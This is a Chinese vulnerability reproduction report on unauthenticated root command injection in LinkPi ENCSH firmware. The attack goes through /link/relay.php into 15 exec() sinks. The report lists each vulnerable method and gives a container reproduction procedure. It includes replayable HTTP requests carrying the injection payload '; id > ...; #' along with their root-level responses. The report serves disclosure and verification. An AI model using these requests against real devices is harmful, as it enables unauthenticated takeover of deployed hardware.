# VULN-relay-ctx-cmdinj-multi —— LinkPi ENCSH 20260930 `/link/relay.php` → `Link\Ctx\*` 未认证命令注入族（代表 sink：`System::systemNetTest` 的 `exec('ping '.$param.' -c1 -W 1')`；同类 15 个方法/字段一并列明）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENCSH（HI3521DV100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:362e488dc7f3b71244d1c1f06135935d33e8d3219161a313ebf4d8db543b4f67`）
- 发现来源：本轮自审（`/link/webflex/link/ctx/*.php` 的 `exec()` 拼接点，`relay.php` 未认证可达）
- 漏洞组件（代表 sink）：`/link/webflex/link/ctx/system.php` 第 86 行 `systemNetTest($param)`
  （第 88 行 `exec('ping '.$param.' -c1 -W 1',$output);`），经 `/link/webflex/link/relay.php` 未认证调用
- 根因：
  1. `/link/webflex/link/relay.php`（无鉴权派发器，CVE-2026-155911 入口）把请求 JSON 的 `url`
     反射派发到任意 `Link\Ctx\*` 类方法、`data` 原样作为唯一参数
     （`$func->invokeArgs($class->newInstance(), [$param['data']])`）。
  2. `Link\Ctx` 下多个方法把 `data` 的字段或整串直接拼进 `exec()`/`shell_exec()` 的 shell 命令
     字符串，无 `escapeshellarg`、无白名单。代表的 `systemNetTest`：

         exec('ping '.$param.' -c1 -W 1', $output);        // system.php:88

     `$param` 即 `data`（字符串）。PoC 传

         data = 127.0.0.1 -c1 -W 1; id > /link/config/<probe>; cat /proc/net/tcp > /link/config/<src>; #

     实际执行 `ping 127.0.0.1 -c1 -W 1; id > /link/config/<probe>; cat /proc/net/tcp > /link/config/<src>; # -c1 -W 1`
     （行尾 `#` 注释掉原模板的 ` -c1 -W 1`；ping 自带 `-c1 -W 1` 使请求及时返回），
     注入命令以 **root** 执行（php-fpm `-R`）。
- 触发（全部经 nginx 80 端口、未认证，一条请求同步生效）：
  `POST /link/relay.php`
  `{"url":"system/systemNetTest","data":"127.0.0.1 -c1 -W 1; id > /link/config/<probe>; cat /proc/net/tcp > /link/config/<src>; #"}`
- 可观察现象（本次实测）：
  - 对照 1：`GET /dashboard.php` → 302 `/login.php`
  - 对照 2：触发前 `GET /config/net_<hex>.txt` → **404**
  - 触发：`POST /link/relay.php` → 200（`data` 为 ping 输出数组，`status: success`）
  - 验证：`GET /config/net_247739ec.txt` → **200** `uid=0(root) gid=0(root) groups=0(root)`
  - 来源：同一注入命令写出的 `/proc/net/tcp` 快照中 `:80` 有 `192.168.65.1` 的
    ESTABLISHED 连接（非回环）
  - 对照 3：触发后 `GET /dashboard.php` → 仍 302
- 证据：`evidence/VULN-relay-ctx-cmdinj-multi.pcap`（86 帧，见 §5）、
  `poc/VULN-relay-ctx-cmdinj-multi.py`、本报告
- 估计严重度：CWE-78（OS 命令注入）→ root RCE，CVSS 3.1
  `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8**

## 2. 同类未认证命令注入方法全表

口径：与 `VULN-relay-systemcrontab-cmd-injection`、`VULN-relay-saveconfigfile-filewrite-rce` 相同——
同一个未认证入口（`relay.php`，CVE-2026-155911 入口）下，**每个方法各自是一个独立的 sink**
（不同函数、不同 `exec()` 调用点、不同入参字段）。按协调者要求本轮合并为 1 条条目，
以下列出全部同类方法；除特别注明外均已在本轮一次性容器内实测（`POST /link/relay.php`
注入 `id > /link/config/<probe>` → `GET /config/<probe>` 200 `uid=0(root)`）。

| # | relay url | 方法（文件:行） | 命令模板（源码） | 可控字段 | 实测 |
|---|---|---|---|---|---|
| 代表 sink | `system/systemNetTest` | `System::systemNetTest` system.php:86（exec:88） | `exec('ping '.$param.' -c1 -W 1',$output)` | `data`（字符串） | ✅ 本轮 PoC |
| 1 | `conf/updateTimezoneConf` | `Conf::updateTimezoneConf` conf.php:102（exec:106） | `exec("cp /link/config/misc/timezone/zoneinfo/".$area."/".$city." /etc/localtime")` | `timeArea` / `timeCity` | ✅ |
| 2 | `conf/setFlipValue` | `Conf::setFlipValue` conf.php:330（exec:333） | `exec("fw_setenv flip ".$flip)` | `flip` | ✅ |
| 3 | `system/setSystemTime` | `System::setSystemTime` system.php:16（exec:18） | `exec("/link/bin/rtc -s time ".$param['time1']." '".$param['time2']."'")` | `time1`（无引号）/ `time2`（单引号内） | ✅ 两者均成功 |
| 4 | `system/startHelp` | `System::startHelp` system.php:69（exec:76） | `exec("/usr/bin/ngrokc ... -AddTun[...Sdname:".$helpCode."] ... > /tmp/ngrok &")` | `helpCode` | ✅ |
| 5 | `system/setPushCrontab` | `System::setPushCrontab` system.php:100（exec:112/127） | `$cron = intval($tm[1]).' '.intval($tm[0]).' * * '.$start['day'];` `exec("sed -i '2s/.*/".$cron." ...autoPush.php start/' /var/spool/cron/crontabs/root")`（stop 同理，行 127） | `start.day` / `stop.day` | ✅ 两者均成功 |
| 6 | `system/formatDisk` | `System::formatDisk` system.php:190（exec:192） | `exec("/link/shell/fusb.sh ".$param["disk"]." ".$param["format"])` | `disk` / `format` | ✅ |
| 7 | `system/tailscale` | `System::tailscale` system.php:303（exec:304） | `exec("/link/shell/tailscale.sh ".$param["cmd"],$output,$return_var)` | `cmd` | ✅ |
| 8 | `root/delRecordFile` | `Root::delRecordFile` root.php:15（exec:16） | `exec('rm /root/usb/'.$param['name'].'* -r')` | `name` | ✅ |
| 9 | `root/changeFacType` | `Root::changeFacType` root.php:124（exec:125–130） | `exec('echo '.$param.' > /link/config/fac'); exec('cp /link/fac/'.$param.'/* /link/ -rd'); …` | `data`（字符串） | ✅ |
| 10 | `root/setColorMode` | `Root::setColorMode` root.php:139（exec:140） | `exec('echo '.$param.' > /link/config/edid/colorMode')` | `data`（字符串） | ✅ |
| 11 | `root/setInputEdidConf` | `Root::setInputEdidConf` root.php:175（exec:176） | `exec('cp /link/config/edid/'.$param.'.bin /link/config/edid/edid.bin')` | `data`（字符串） | ✅ |
| 12 | `root/setOutputEdidConf` | `Root::setOutputEdidConf` root.php:180（exec:181） | `exec('cp /link/config/edid/'.$param.'.bin /link/config/edid/it6630.bin')` | `data`（字符串） | ✅ |
| 13 | `root/delCustomEdid` | `Root::delCustomEdid` root.php:185（exec:186） | `exec("rm -f /link/config/edid/".$param["edid"])` | `edid` | ✅ |
| 14 | `root/addCustomEdid` | `Root::addCustomEdid` root.php:189（exec:191） | `exec("mv /link/config/edid/@it6630.bin /link/config/edid/".$filename.".bin")` | `edid` | ✅ |
| （已单列） | `system/setSystemCrontab` | `System::setSystemCrontab` system.php:32（exec:41） | `exec("sed -i '1s/.*/".$cron." \/link\/shell\/reboot.sh/' ...")` | `time` / `day` | 已交付 `VULN-relay-systemcrontab-cmd-injection` |
| （已单列） | `root/delResFile` | `Root::delResFile` root.php:9（exec:11） | `exec('rm /link/res/' . $param)` | `data` | 已交付 `CVE-2026-155911` |

未列（源码核对后确认不可注入，或入参不是请求 `data`）：
`system.php` `getMountDiskSpace`（`$mountDir` 固定 `/root/usb`）、`checkCapVideo`（`escapeshellcmd`）、
`getLocalDisk`（`$item` 来自 `ls /dev/sd*` 输出，不是 `data`）、`changeWebVersion`（`exec("sync && reboot")` 无入参）、
`conf.php` `handleUsbMediaFiles`（`escapeshellarg($dir)`，`$dir` 固定 `/root/usb/`）、
`conf.php` `updateDeveloperConf`（`$param["current"]` 只用于相等比较，进 shell 的 `$basePath` 固定）、
`conf.php` `updateRemoteConf` / `updateLedConf`（`shell_exec`/`exec` 串是字面量）、
`upgrade.php` `checkHelpNet`（`$this->helpServer` 为类内属性，不走 `data`）、
`root.php` `copyStorageFile`（`escapeshellarg($src)`/`escapeshellarg($dest)`）。

**为何与 CVE-2026-155911 的 `delResFile` 不是同一个 sink**：

- CVE-2026-155911 的 sink 是 `Root::delResFile`（root.php:11 `exec('rm /link/res/' . $param)`）。
  给 `delResFile` 的 `$param` 加 `escapeshellarg`、过滤 `/` 或禁止 `;` 只影响那一个调用点。
- 上表每个方法是**另一个函数、另一条 `exec()` 语句、另一组字段**（如 `systemNetTest` 的
  `ping '.$param.' -c1 -W 1'`、`formatDisk` 的 `fusb.sh ...`、`setSystemTime` 的 `rtc -s time ...`）。
  修 `delResFile` 不会改变它们的字符串拼接；必须逐个方法做参数转义/白名单（或让 `relay.php`
  拒绝未登录调用）。这也是按协调者口径与 `VULN-relay-saveconfigfile-filewrite-rce`、
  `VULN-relay-systemcrontab-cmd-injection` 分别单列的原因：共享入口，不同 sink。

## 3. 复现环境

- 固件/镜像（本轮 ENCSH 实测环境）：
  - 固件 zip sha256 `9b45e5eba7bb44c863fb6fd0531a0cf48f7640f98906feb50932f6f3a9221004`；
    `rootfs.img` sha256 `f8b107ea895dc92630fae13fc7b84715d28929e38af6e6c1561cfeb8aa5dd5c2`
  - 镜像 `linkpi-encsh:20260930`，digest
    `sha256:362e488dc7f3b71244d1c1f06135935d33e8d3219161a313ebf4d8db543b4f67`
  - `docker run -itdP` 只发布 80/tcp（宿主机随机端口，本轮为 57173）；nginx/1.22.1、PHP/8.0.28、
    php-fpm `-R`（root）
- 本轮改动：无（镜像未改，不需要 docker exec / watcher）。

- ENCSH 平台差异（与 ENC1 20260930 逐文件对比，用于本次迁移核验）：
  - 芯片 **HI3521DV100**（ENC1 为 HI3520DV400）；`/link/webflex` 全部 PHP、`/link/shell/*` 脚本、
    `/usr/nginx/conf/*`、`/usr/php/etc/*` 与 ENC1 20260930 **逐字节一致**（sha256 比对无差异）。
  - 二进制：`bin/busybox`、`usr/php/sbin/php-fpm`、`usr/nginx/sbin/nginx` 及 `/link/bin/*`
    的 sha256 与 ENC1 完全相同（BusyBox 1.20.2、PHP 8.0.28、nginx/1.22.1 +
    nginx-http-flv-module 1.2.4 均相同）。
  - 文件差集：ENCSH 缺 `link/bin/PTZ`、`link/impt/openFont.ttf`、`ko/extdrv/8821cu.ko`、
    `ko/extdrv/8852bu.ko`；`/link/config` 下与硬件相关的 `board.json`/`hardware.json`/`gpio.json`/
    `group.json`/`config.json`/`videoBuffer.json`/`edid/edid.bin`/`fac` 内容不同
    （机型 ENCSH：SDI+HDMI、4 路解码、4K30）。
  - ENCSH 固件：`rootfs-encsh-20260930.zip`（70,549,671 字节，HTTP 200，Last-Modified 2026-10-10），
    zip sha256 `9b45e5eba7bb44c863fb6fd0531a0cf48f7640f98906feb50932f6f3a9221004`；`rootfs.img`（UBI，85,037,056 字节）sha256 `f8b107ea895dc92630fae13fc7b84715d28929e38af6e6c1561cfeb8aa5dd5c2`；解包出 UBIFS 卷
    `476251872/ubifs`（`ubireader_extract_files` + `tools/fix_perms.py` 还 inode 权限：
    dirs=302, files=1954, exec=824, links=1555）。
  - 镜像 `linkpi-encsh:20260930` digest `sha256:362e488dc7f3b71244d1c1f06135935d33e8d3219161a313ebf4d8db543b4f67`；`docker run -itdP` 只发布 80/tcp。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_encsh_20260930 linkpi-encsh:20260930
PORT=$(docker port linkpi_encsh_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/dashboard.php -> 302
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-ctx-cmdinj-multi.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-ctx-cmdinj-multi \
    --capture-port "$PORT" --iface lo0 --timeout 90 --project .
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（每次运行随机 `<probe>`/`<src>` 名；除 §5 注明的 keep-alive 连接外，
每个请求都带 `X-Repro-Nonce`）：

| # | 方法/路径 | 结果 |
|---|---|---|
| 1 | 打开 `Connection: keep-alive` 的 `GET /dashboard.php` 并保持（来源证据） | 302 |
| 2 | `GET /dashboard.php` | 302 `/login.php`（对照） |
| 3 | `GET /config/net_<hex>.txt` | 404（对照） |
| 4 | `POST /link/relay.php` `system/systemNetTest`（`data` 含 `; id > …; #`） | 200 `success` |
| 5 | 轮询 `GET /config/net_<hex>.txt`（每 0.3s，≤20s） | 立即 200，`uid=0(root)` |
| 6 | `GET /config/net_src_<hex>.txt` | 200，ESTABLISHED `172.17.0.11:80 <- 192.168.65.1:<port>` |
| 7 | `GET /dashboard.php` | 仍 302 |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-849d3a1318e0798e573757dc
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=2f770714320107f762ffb41c992c5639; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /config/net_<hex>.txt` → 404

```http
GET /config/net_a9437329.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-849d3a1318e0798e573757dc
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：触发：未认证 `POST /link/relay.php` → `system/systemNetTest`，`data` 拼 `; id > …; cat /proc/net/tcp > …; #`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 155
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-849d3a1318e0798e573757dc
Connection: close

{"url": "system/systemNetTest", "data": "127.0.0.1 -c1 -W 1; id > /link/config/net_a9437329.txt; cat /proc/net/tcp > /link/config/net_src_0d43c6ea.txt; #"}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=2309760ca7f68c073ba72da719795dc5; path=/

{
    "data": [
        "PING 127.0.0.1 (127.0.0.1): 56 data bytes",
        "64 bytes from 127.0.0.1: seq=0 ttl=64 time=0.268 ms",
        "",
        "--- 127.0.0.1 ping statistics ---",
        "1 packets transmitted, 1 packets received, 0% packet loss",
        "round-trip min\/avg\/max = 0.268\/0.268\/0.268 ms"
  …
```

### 第 4 步：读回：`GET /config/net_<hex>.txt` → `uid=0(root)`

```http
GET /config/net_a9437329.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-849d3a1318e0798e573757dc
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(root) groups=0(root)
```

### 第 5 步：来源：`GET /config/net_src_<hex>.txt`

```http
GET /config/net_src_0d43c6ea.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-849d3a1318e0798e573757dc
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
  11: 050011AC:0050 0141A8C0:6797 01 00000000:00000000 00:00000000 00000000     0        0 452938543 2 000000008c0addf3 20 4 31 10 -1
  12: 0100007F:818C 0100007F:2328 01 00000000:00000000 00:00000000 00000000     0        …
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-relay-ctx-cmdinj-multi.pcap`
- 帧数：**86**；sha256：`8777a1773c6330b3258ccd5de069105851ec81471a99322077a5a8bf569b4478`
- 本次运行 nonce：`RV-849d3a1318e0798e573757dc`（`MANIFEST.json` 同名；PCAP 原始字节含该 `X-Repro-Nonce` 共 **6** 处，证明抓包来自本次 PoC 运行）
- 抓包参数：iface `lo0`，过滤 `tcp port 57173`（宿主发布端口）；时间窗 2026-12-20T01:56:50Z – 2026-12-20T01:56:52Z；状态目录 `~/.cache/vuln-repro-capture/`；`evidence/MAP.tsv` 已登记
- HTTP 请求/响应帧序列（tshark 复核：7 个 HTTP 请求、7 个 HTTP 响应）：
  - 帧 4 `GET /dashboard.php` → 帧 7 (**302**)
  - 帧 13 `GET /dashboard.php` → 帧 15 (**302**)
  - 帧 25 `GET /config/net_a9437329.txt` → 帧 27 (**404**)
  - 帧 38 `POST /link/relay.php` → 帧 41 (**200**)
  - 帧 51 `GET /config/net_a9437329.txt` → 帧 53 (**200**)
  - 帧 63 `GET /config/net_src_0d43c6ea.txt` → 帧 65 (**200**)
  - 帧 79 `GET /dashboard.php` → 帧 81 (**302**)

### 5.2 关键响应（本次抓包）

- 帧 7（stream 0）→ HTTP **302**（空 body）
- 帧 15（stream 1）→ HTTP **302**（空 body）
- 帧 27（stream 2）→ HTTP **404**，body: `<html> <head><title>404 Not Found</title></head> <body> <center><h1>404 Not Found</h1></center> <hr><center>nginx/1.22.1</center> </body> </html>`
- 帧 41（stream 3）→ HTTP **200**，body: `{ "data": [ "PING 127.0.0.1 (127.0.0.1): 56 data bytes", "64 bytes from 127.0.0.1: seq=0 ttl=64 time=0.268 ms", "", "--- 127.0.0.1 ping statistics ---…`
- 帧 53（stream 4）→ HTTP **200**，body: `uid=0(root) gid=0(root) groups=0(root)`
- 帧 65（stream 5）→ HTTP **200**，body: `sl local_address rem_address st tx_queue rx_queue tr tm->when retrnsmt uid timeout inode 0: 00000000:0050 00000000:0000 0A 00000000:00000000 00:000000…`
- 帧 81（stream 6）→ HTTP **302**（空 body）

### 5.3 判定

- `repro-verify.sh` 动态验证结论：**PASS**（PoC 末行协议行与退出码 0 一致；PCAP 含本次 nonce）。
- PoC 协议行：`REPRO_VERDICT: PASS GET /config/net_a9437329.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1`
- 判定依据与对照见 §1、§6；本次运行 full PoC 输出见抓包对应请求（`关键步骤 HTTP 报文` 节）。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 对照 1 | `GET /dashboard.php` 无会话 | 302 `/login.php` | 302 |
| 对照 2 | 触发前 `GET /config/<probe>.txt` | 404 | 404 |
| 触发 | `POST /link/relay.php` `system/systemNetTest` | 200 `success` | 200 |
| 验证 | 触发后 `GET /config/<probe>.txt` | 200 含 `uid=0(root)` | 200 命中 |
| 来源 | 注入命令写 `/proc/net/tcp` | 非回环 ESTABLISHED :80 | `192.168.65.1` |
| 对照 3 | 触发后 `GET /dashboard.php` | 仍 302 | 302 |

## 7. 本轮其他与边界

- 本轮按协调者要求只出 1 条合并条目（`VULN-relay-ctx-cmdinj-multi`），
  上表 15 个代表/同类 sink 中，1 个进 PoC/pcap，其余 14 个在一次性容器内以同样方式实测成功
  （各写一个 `/link/config/t_*.txt` 探针，`GET /config/t_*.txt` 200 `uid=0(root)`），
  结果记入 §2 表格，未各自出条目/证据。
- 未做：真机上逐个方法向 cron/ngrokc/rtc/fw_setenv 的后续副作用（对 RCE 判定不必要，
  注入已在 `exec()` 内完成）；`root/changeFacType` 会顺带执行 `cp/chmod/rm`（一次性容器内测的）；
  `upgrade.php::checkHelpNet` 不走请求参数，未算入。
- 边界同前：容器内 `fw_setenv`（无 `/dev/mtd0`）、`rtc`、`ngrokc` 等二进制不可用/报错，
  但注入命令在其之前/并列执行。

## 8. 参考

- 固件 `/link/webflex/link/relay.php`、`/link/webflex/link/ctx/system.php`、`conf.php`、`root.php`
- `/usr/nginx/conf/web.conf`（`location /config/ { alias /link/config/; }`）
- 本报告 §3（镜像/固件环境、delResFile sink）、
  `REPORT-VULN-relay-saveconfigfile-filewrite-rce.md`、
  `REPORT-VULN-relay-systemcrontab-cmd-injection.md`（同入口、不同 sink 的先前条目）
